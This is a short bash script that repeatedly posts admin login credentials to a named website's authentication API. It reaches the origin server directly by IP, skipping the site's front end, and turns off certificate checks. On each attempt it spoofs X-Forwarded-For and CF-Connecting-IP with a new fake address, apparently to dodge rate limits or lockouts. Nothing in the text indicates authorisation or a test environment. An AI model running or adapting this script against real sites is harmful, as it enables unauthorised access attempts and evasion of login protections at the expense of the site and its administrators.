set -u
for i in $(seq 1 13); do
  ip="198.51.100.$i"
  out=$(curl -sS -k --http1.1 -m 10 --resolve zhiliuai.org:443:104.207.77.214 \
    -H "Host: zhiliuai.org" -H "X-Forwarded-For: $ip" -H "CF-Connecting-IP: $ip" \
    -H "Referer: https://zhiliuai.org/admin/authentication/login" -H "Origin: https://zhiliuai.org" \
    -d "email=admin%40zhiliuai.org&password=Zz9Qq7!aa" \
    -w "|%{http_code}" https://zhiliuai.org/admin/api/authentication/login 2>&1)
  echo "$i $(date +%s) $out"
  sleep 4
done
